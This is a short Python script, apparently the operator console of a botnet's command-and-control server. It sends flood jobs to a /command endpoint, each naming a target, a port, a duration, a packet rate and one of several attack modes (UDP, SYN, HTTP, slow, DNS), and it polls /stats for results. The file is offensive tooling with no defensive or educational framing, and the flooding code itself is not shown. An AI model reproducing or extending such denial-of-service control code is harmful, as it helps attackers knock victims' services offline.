# controller.py
import sys, json, time, argparse, urllib.request

C2 = "http://127.0.0.1:8000"

def post(path, data):
    req = urllib.request.Request(f"{C2}{path}",
        data=json.dumps(data).encode(),
        headers={"Content-Type": "application/json"})
    return json.loads(urllib.request.urlopen(req, timeout=10).read())

def get(path):
    return json.loads(urllib.request.urlopen(f"{C2}{path}", timeout=10).read())

def start(args):
    job = {"target": args.target, "mode": args.mode,
           "port": args.port, "duration": args.duration, "pps": args.pps}
    print(post("/command", job))

def watch(args):
    while True:
        print(get("/stats"))
        time.sleep(args.interval)

if __name__ == "__main__":
    p = argparse.ArgumentParser(prog="controller.py")
    sub = p.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("start")
    s.add_argument("target")
    s.add_argument("--mode", default="http",
                   choices=["udp", "syn", "http", "slow", "dns"])
    s.add_argument("--port", type=int, default=80)
    s.add_argument("--duration", type=int, default=60)
    s.add_argument("--pps", type=int, default=1000)
    s.set_defaults(fn=start)

    w = sub.add_parser("watch")
    w.add_argument("--interval", type=int, default=5)
    w.set_defaults(fn=watch)

    a = p.parse_args()
    a.fn(a)
